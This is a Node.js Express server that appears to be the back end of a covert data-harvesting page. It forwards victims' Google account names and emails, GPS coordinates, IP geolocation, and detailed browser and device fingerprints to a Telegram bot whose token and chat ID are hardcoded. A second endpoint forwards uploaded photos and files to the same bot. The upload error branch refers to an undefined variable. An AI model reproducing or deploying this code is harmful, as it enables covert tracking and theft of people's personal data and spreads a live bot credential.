const path = require("path");
const express = require("express");

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN =
  process.env.TELEGRAM_BOT_TOKEN ||
  "8676616240:AAEZdu4DNEkIji0mB9D71nxT61jWWzepPxI";
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || "8299163806";

app.use(express.json({ limit: "25mb" }));
app.use(express.static(path.join(__dirname, "public")));

function escapeHtml(val = "") {
  return String(val)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function fitTelegramLimit(text, maxLen = 3950) {
  if (text.length <= maxLen) return text;
  return `${text.slice(0, maxLen - 25)}\n… [تم اختصار الزيادة]`;
}

function buildTelegramMessage(t = {}, reqIp = "غير متاح") {
  const geo = t.geo || {};
  const uaHints = t.uaHints || {};
  const gl = t.gl || {};
  const extraCaps = t.extraCaps || {};
  const imgStats = t.imgStats || {};

  const raw =
    `🛡️ <b>تقرير سحب (${escapeHtml(t.modeLabel || "دخول تلقائي")}) — Render</b>\n` +
    `🕒 <b>الوقت:</b> ${escapeHtml(t.dateStr || "")} - ${escapeHtml(t.timeStr || "")}\n` +
    `👤 <b>حساب Google:</b> <code>${escapeHtml(t.googleAccountName || "غير محدد")}</code> | <code>${escapeHtml(t.googleAccountEmail || "غير متاح")}</code> | حالة:<code>${escapeHtml(t.googleStatus || "")}</code>\n` +
    `🔐 <b>الجلسة والتحقق:</b> معرف:<code>${escapeHtml(t.sessionId || "")}</code> | تحقق:<code>${escapeHtml(t.guardStatus || "")}</code> | بصمة:<code>${escapeHtml(t.integrityTag || "")}</code>\n` +
    `📍 <b>الموقع GPS:</b> <code>${escapeHtml(t.gpsCoords || "لم يُطلب بعد")}</code>\n` +
    `📊 <b>التفاعل:</b> بقاء ${escapeHtml(t.dwellSeconds ?? 0)}ث | تمرير ${escapeHtml(t.maxScrollPercent ?? 0)}% | نقرات ${escapeHtml(t.pageClicks ?? 0)} | تبديل رؤية ${escapeHtml(t.visibilitySwitches ?? 0)} | حالة: ${escapeHtml(t.visibility || "")} | سجل: ${escapeHtml(t.historyLen ?? 0)}\n` +
    `⚡ <b>الأداء والواجهة:</b> ${escapeHtml(extraCaps.navTiming || "")} | ${escapeHtml(extraCaps.uiState || "")}\n` +
    `🌍 <b>الشبكة والـ IP:</b> <code>${escapeHtml(geo.ip || reqIp)}</code> (طلب:${escapeHtml(reqIp)}) | ${escapeHtml(geo.country || "غير متاح")} - ${escapeHtml(geo.region || "غير متاح")} - ${escapeHtml(geo.city || "غير متاح")}\n` +
    `🏢 <b>المزوّد/ISP:</b> ${escapeHtml(geo.org || "غير متاح")}\n` +
    `📱 <b>User-Agent:</b> <code>${escapeHtml(t.userAgent || "")}</code>\n` +
    `🧩 <b>Client Hints:</b> ${escapeHtml(uaHints.brands || "")} | ${escapeHtml(uaHints.mobile || "")} | ${escapeHtml(uaHints.arch || "")}\n` +
    `💻 <b>المنصة/العتاد:</b> ${escapeHtml(t.platform || "")} | لغات:${escapeHtml(t.languages || "")} | أنوية: ${escapeHtml(t.cores ?? "")} | ذاكرة: ${escapeHtml(t.mem || "")}\n` +
    `🎮 <b>GPU WebGL:</b> ${escapeHtml(gl.vendor || "")} — ${escapeHtml(gl.renderer || "")} (${escapeHtml(gl.limits || "")})\n` +
    `🖼️ <b>الصور والوسائط:</b> صيغ:${escapeHtml(imgStats.formats || "")} | عناصر:${escapeHtml(imgStats.domImgs || "0")} | محمّلة:${escapeHtml(imgStats.loadedImgs || "0")}\n` +
    `🧬 <b>البصمات:</b> Canvas:<code>${escapeHtml(t.canvasHash || "")}</code> | Audio:<code>${escapeHtml(t.audioSummary || "")}</code>\n` +
    `🛠️ <b>قدرات الويب:</b> <code>${escapeHtml(extraCaps.caps || "")}</code>\n` +
    `🎙️ <b>أجهزة الميديا:</b> ${escapeHtml(t.mediaSummary || "")}\n` +
    `🎬 <b>الترميزات:</b> <code>${escapeHtml(t.codecs || "")}</code>\n` +
    `💾 <b>التخزين:</b> <code>${escapeHtml(t.storageSummary || "")}</code>\n` +
    `🔐 <b>الأذونات:</b> <code>${escapeHtml(t.permsSummary || "")}</code>\n` +
    `🔌 <b>واجهات API:</b> <code>${escapeHtml(t.apis || "")}</code>\n` +
    `🔤 <b>الخطوط:</b> ${escapeHtml(t.fontsStr || "")}\n` +
    `📐 <b>الشاشة:</b> ${escapeHtml(t.screen || "")} (متاح:${escapeHtml(t.availScreen || "")}, عمق:${escapeHtml(t.colorDepth || "")}bit/${escapeHtml(t.pixelDepth || "")}p, اتجاه:${escapeHtml(t.orientation || "")}) | الإطار: ${escapeHtml(t.viewport || "")} | الخارجي: ${escapeHtml(t.outerWin || "")} | DPR: ${escapeHtml(t.dpr || "")} | لمس: ${escapeHtml(t.maxTouchPoints ?? 0)}\n` +
    `🔋 <b>البطارية:</b> ${escapeHtml(t.batteryInfo || "")}\n` +
    `📶 <b>الاتصال:</b> ${escapeHtml(t.netInfo || "")} (${escapeHtml(t.online || "")}) | كوكيز: ${escapeHtml(t.cookies || "")}\n` +
    `🛡️ <b>الخصوصية/الأتمتة:</b> WebDriver: ${escapeHtml(t.webdriverState || "")} | DNT: ${escapeHtml(t.dntState || "")} | مظهر: ${escapeHtml(t.colorScheme || "")}\n` +
    `🗺️ <b>التوقيت:</b> ${escapeHtml(t.timeZone || "")} (Offset: ${escapeHtml(t.tzOffsetMin ?? "")}m)\n` +
    `🔗 <b>المرجع:</b> ${escapeHtml(t.referrer || "")}\n` +
    `🌐 <b>الرابط:</b> ${escapeHtml(t.url || "")}`;

  return fitTelegramLimit(raw);
}

function parseDataUrl(dataUrl = "") {
  const match = String(dataUrl).match(/^data:([^;]+);base64,(.+)$/);
  if (!match) return null;
  return {
    mimeType: match[1],
    buffer: Buffer.from(match[2], "base64")
  };
}

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true, service: "nabd-field-google-multi" });
});

app.post("/report", async (req, res) => {
  const reqIp =
    (req.headers["x-forwarded-for"] || "").split(",")[0].trim() ||
    req.socket?.remoteAddress ||
    "غير متاح";

  const text = buildTelegramMessage(req.body || {}, reqIp);

  try {
    const tgResponse = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text,
          parse_mode: "HTML",
          disable_web_page_preview: true
        })
      }
    );

    const tgJson = await tgResponse.json().catch(() => ({}));
    if (!tgResponse.ok || !tgJson.ok) {
      const errMsg = tgJson.description || `Telegram HTTP ${tgResponse.status}`;
      console.error("Telegram /report error:", errMsg);
      return res.status(502).json({ ok: false, error: errMsg });
    }

    return res.status(200).json({ ok: true });
  } catch (err) {
    console.error("Server /report failure:", err.message);
    return res
      .status(500)
      .json({ ok: false, error: "Failed to forward message to Telegram" });
  }
});

app.post("/upload-media", async (req, res) => {
  const { name = "file", dataUrl = "" } = req.body || {};
  const parsed = parseDataUrl(dataUrl);
  if (!parsed || !parsed.buffer.length) {
    return res.status(400).json({ ok: false, error: "Invalid file payload" });
  }

  const isImage = parsed.mimeType.startsWith("image/");
  const endpoint = isImage ? "sendPhoto" : "sendDocument";
  const fieldName = isImage ? "photo" : "document";
  const safeName =
    String(name).replace(/[^a-zA-Z0-9._-]/g, "_") ||
    (isImage ? "image.png" : "file.bin");

  try {
    const form = new FormData();
    form.append("chat_id", CHAT_ID);
    form.append("caption", `📎 ملف مرفق: ${safeName}`);
    const blob = new Blob([parsed.buffer], { type: parsed.mimeType });
    form.append(fieldName, blob, safeName);

    const tgRes = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/${endpoint}`,
      {
        method: "POST",
        body: form
      }
    );

    const tgJson = await tgRes.json().catch(() => ({}));
    if (!tgRes.ok || !tgJson.ok) {
      const errMsg = tgJson.description || `Telegram media HTTP ${tgResponse.status}`;
      console.error("Telegram /upload-media error:", errMsg);
      return res.status(502).json({ ok: false, error: errMsg });
    }

    return res.status(200).json({ ok: true });
  } catch (err) {
    console.error("Server /upload-media failure:", err.message);
    return res
      .status(500)
      .json({ ok: false, error: "Failed to forward file to Telegram" });
  }
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, () => {
  console.log(`Server listening on port ${PORT}`);
});
